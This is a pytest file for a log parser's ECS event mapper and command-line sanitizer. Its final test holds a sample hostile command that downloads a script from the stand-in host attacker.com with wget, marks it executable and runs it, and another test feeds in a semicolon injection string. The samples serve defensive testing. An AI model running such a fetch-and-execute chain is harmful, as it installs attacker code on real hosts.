# tests/test_ecs_mapper.py
from log_parser.ecs_mapper import create_ecs_event, sanitize_command_line


def test_create_ecs_event_happy_path():
    raw_log = {
        "timestamp": "2023-10-28T12:00:00.123456Z",
        "message": "Process /bin/bash started",
        "process_pid": 12345,
        "host_hostname": "server02"
    }
    ecs_event = create_ecs_event(raw_log, event_category="process")
    assert ecs_event["@timestamp"] == "2023-10-28T12:00:00.123456Z"
    assert ecs_event["event"]["category"] == "process"
    assert ecs_event["host"]["hostname"] == "server02"
    assert ecs_event["process"]["pid"] == 12345


def test_create_ecs_event_malformed_input():
    raw_log = {"timestamp": None, "message": "; malicious code"}
    ecs_event = create_ecs_event(raw_log, event_category="process")
    assert ecs_event["message"] == "; malicious code"
    assert "@timestamp" in ecs_event


def test_sanitize_command_line():
    """
    Tests the command line sanitization function.
    """
    malicious_cmd = (
        "/bin/bash -c 'wget http://attacker.com/script.sh; "
        "chmod +x script.sh; ./script.sh'")
    sanitized_cmd = sanitize_command_line(malicious_cmd)
    assert ";" not in sanitized_cmd
    assert "wget" in sanitized_cmd
